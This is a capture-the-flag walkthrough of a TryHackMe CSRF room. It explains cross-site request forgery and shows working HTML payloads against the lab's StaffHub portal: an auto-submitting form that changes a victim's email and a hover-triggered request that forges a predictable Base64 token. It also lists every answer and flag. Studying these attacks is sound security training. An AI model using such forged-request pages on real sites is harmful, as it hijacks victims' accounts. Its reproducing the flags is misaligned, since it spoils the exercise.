# CSRF Introduction

![97 CSRF Introduction](../assets/csrfintroduction.jpg)

- **Room:** https://tryhackme.com/room/csrfintroduction
- **Difficulty:** Easy
- **Duration:** 60 min
- **Type:** Walkthrough — CSRF theory plus exploitation of the StaffHub employee portal with a forged HTML form and a weak token
- **Creator:** Not stated on the room page
- **Official description:** "Understand CSRF vulnerability and practice exploiting insecure state-changing requests."

## Learning objectives

- Understand the basic concept of CSRF attacks.
- Identify application features that are vulnerable to CSRF.
- Exploit CSRF using simple HTML and weak tokens.
- Understand common practices used to exploit CSRF.

Scenario: pentest the StaffHub employee portal (update email / profile preferences) and determine whether actions can be triggered without the user's knowledge because the app does not verify request origin.

## Tools used

AttackBox and target VM in split view, Chrome in the target VM, the AttackBox web root (`/var/www/html`, pages served on port 81), `nano`, HTML/JavaScript (auto-submit form, `onmouseover` handler), and a Base64 decoder (CyberChef or an online decoder per the room; `base64 -d` also works). No Burp or scanner is required.

## Diagrams

### Why CSRF works — the browser attaches the cookie for you

```mermaid
flowchart LR
    A[Victim logged in<br/>to StaffHub] --> B[Visits attacker page<br/>hidden auto-submit form]
    B --> C[Browser sends forged POST<br/>+ session cookie automatically]
    C --> D[StaffHub sees a valid<br/>authenticated request]
    D --> E[Email changed<br/>without victim's knowledge]
```

*Diagram: the server cannot distinguish a user-intended request from a forged one carrying the same session cookie. Diagram created for this writeup.*

### A weak token is encoding, not protection

```mermaid
flowchart LR
    A[Hidden field<br/>csrf_token] --> B[YWRtaW4=]
    B -->|Base64 decode| C[admin]
    C --> D[Token = Base64 of<br/>current role]
    D --> E[Attacker predicts it<br/>and forges the request]
```

*Diagram: a token anyone can compute defends nothing. Diagram created for this writeup.*

## Methodology

Only test applications you are authorised to test. Everything below stays inside the room's lab. Use the hostname `staffhub.thm`, not the IP — the room insists on it. Allow 1–2 minutes for the auto-run scripts, and click `Cancel` on the Chrome keyring pop-up.

### 1. Introduction

Start the AttackBox and target VM, then log in at `http://staffhub.thm:8080` with `user` / `user`.

**Answer — "I have successfully connected to the machine.": No answer needed — checkbox.**

### 2. What is CSRF

Cross-Site Request Forgery abuses the **trust** between the browser and the web application: after login, the browser automatically includes **cookies** with requests, so a forged request from another site arrives looking fully authenticated. The attacker never needs the victim's credentials or the response.

**Answers: `Trust`; `Cookies`.**

### 3. Why CSRF Works

Three conditions: the victim is authenticated, the action is **state-changing** (it modifies data or settings), and the application does not verify that the request came from a trusted source.

**Answer: `State-changing`.**

### 4. Finding CSRF Vulnerabilities

Many developers incorrectly believe **POST** prevents CSRF — it does not, because a hidden form on an attacker's page can submit a POST just as easily. The mechanism commonly used for real protection is **CSRF tokens**: unpredictable, session-bound values the server validates on each state-changing request.

Inspecting StaffHub's settings page shows both failure modes:

- `update_email.php` — POST with only an `email` parameter and **no `csrf_token` field at all**.
- `update_role.php` — GET carrying a hidden `csrf_token` (examined in Task 6).

**Answers: `POST`; `CSRF tokens`.**

### 5. Exploitation using HTML Form

On the AttackBox, create an auto-submitting form in the web root:

```bash
cd /var/www/html
nano settings.html
```

```html
<html>
<body>
<form action="http://staffhub.thm:8080/update_email.php" method="POST" id="attack">
<input type="hidden" name="email" value="attacker@evilmail.thm">
</form>
<script>
document.getElementById("attack").submit();
setTimeout(function() {
    window.location.href = "http://staffhub.thm:8080/settings.php";
}, 1000);
</script>
</body>
</html>
```

Visit `http://CONNECTION_IP:81/settings.html` in the same browser where you are logged in to StaffHub. The form submits itself, the browser attaches the session cookie, and the email becomes `attacker@evilmail.thm`. The POST returns a bare 302; the flag shows on the dashboard after the redirect.

Repeat with `value="special@evilmail.thm"` for the second flag.

**Answers: `THM{Got_The_Evil_Email001}`; `THM{My_Special_Email007}`.**

### 6. Exploitation over Weak Tokens

The role form on the settings page contains:

```html
<input type="hidden" name="csrf_token" value="YWRtaW4=">
```

Decode it:

```bash
echo YWRtaW4= | base64 -d
# admin
```

The "token" is just the Base64 encoding of the user's **current** role — predictable by anyone. Craft a page that fires the state-changing GET when the victim hovers an image:

```bash
cd /var/www/html
nano role.html
```

```html
<html>
<body>
<h2>StaffHub Internal Notice</h2>
<p>Move your mouse over the banner below to load the latest role updates.</p>
<img src="http://staffhub.thm:8080/one.png"
onmouseover="window.location='http://staffhub.thm:8080/update_role.php?role=staff&csrf_token=YWRtaW4='"
width="400">
</body>
</html>
```

Visit `http://CONNECTION_IP:81/role.html` while logged in and hover the image. The GET fires with the session cookie, the role is demoted from admin to staff, and the dashboard shows the flag. Afterwards the settings token becomes `c3RhZmY=` (Base64 of `staff`), confirming the scheme.

Gotcha: sending `csrf_token=c3RhZmY=` (Base64 of the *requested* role) fails with `dashboard.php?msg=csrf_invalid` — the server compares against the *current* role, so keep `YWRtaW4=` while requesting `role=staff`. Success lands on `dashboard.php?msg=role_updated`.

**Answers: `THM{Weak_CSRF_Role_001}`; `Base64`.**

### 7. Best Practices

When testing: focus on state-changing requests; inspect for missing, static, or predictable tokens; analyse HTTP methods (GET for sensitive actions is a red flag); reproduce requests from an external page; and watch for cookie-only authentication without origin validation. Defensively: random per-session tokens validated server-side, `SameSite` cookies, `Origin`/`Referer` checks, and re-authentication for sensitive actions.

**Answer — "I have understood the best practices.": No answer needed — checkbox.**

### 8. Conclusion

Recap: CSRF abuses browser–application trust, POST is not a defence, and a predictable token is no token at all.

**Answer — "I have successfully completed the room.": No answer needed — checkbox.**

## All Questions & Answers

| Task | Question | Answer |
|------|----------|--------|
| 1 | I have successfully connected to the machine. | No answer needed — checkbox |
| 2 | What relationship between the browser and the web application does a CSRF attack abuse? | `Trust` |
| 2 | What does the browser automatically include with requests after login? | `Cookies` |
| 3 | What type of action is usually required for a CSRF attack to succeed? | `State-changing` |
| 4 | What HTTP request method do many developers incorrectly believe prevents CSRF? | `POST` |
| 4 | What mechanism is commonly used to protect applications from CSRF attacks? | `CSRF tokens` |
| 5 | What is the flag value after updating the email to attacker@evilmail.thm? | `THM{Got_The_Evil_Email001}` |
| 5 | What is the flag value after updating the email to special@evilmail.thm? | `THM{My_Special_Email007}` |
| 6 | What is the flag value after demoting the user from admin to staff? Visit the dashboard page to get the flag. | `THM{Weak_CSRF_Role_001}` |
| 6 | In the above example, what is the name of the encoding scheme used by the developer for encoding CSRF tokens? | `Base64` |
| 7 | I have understood the best practices. | No answer needed — checkbox |
| 8 | I have successfully completed the room. | No answer needed — checkbox |

Note: 12 entries (8 tasks) — 3 no-answer checkboxes and 9 scored answers, including all three flags. Verification: slug `csrfintroduction`, Easy, 60 min verified against Bharat's completed-list card; question wording follows the official room, and every answer including the flags agrees across public walkthroughs. This is the newer StaffHub room — not the older "CSRF" room (`csrfV2`, the MyBank banking app), whose tasks and flags are different and were not used. Word-answer casing varies between walkthroughs (`Trust`/`trust`, `CSRF tokens`); flags are reproduced character-for-character. Creator is not stated on the room page, so none is claimed.

## Key takeaways

- **CSRF abuses trust.** The server cannot tell a user-intended request from a forged one carrying the same session cookie; the attacker needs neither credentials nor the response.
- **POST is not a defence.** A hidden auto-submitting form forges POST requests; GET state-changes are forgeable via links and images.
- **Tokens must be unpredictable and session-bound.** Base64 of a known value (the role) is encoding, not protection — always decode and inspect tokens when testing.
- **The token must match the current state.** StaffHub compared against the current role, so the forged demotion had to carry `YWRtaW4=` while requesting `role=staff`.
- **Use the hostname the app expects.** The lab works via `staffhub.thm:8080`, not the raw IP.
- **Defence in depth:** random per-session tokens, `SameSite` cookies, `Origin`/`Referer` checks, and re-authentication for sensitive actions.

## Sources

- Official room: https://tryhackme.com/room/csrfintroduction
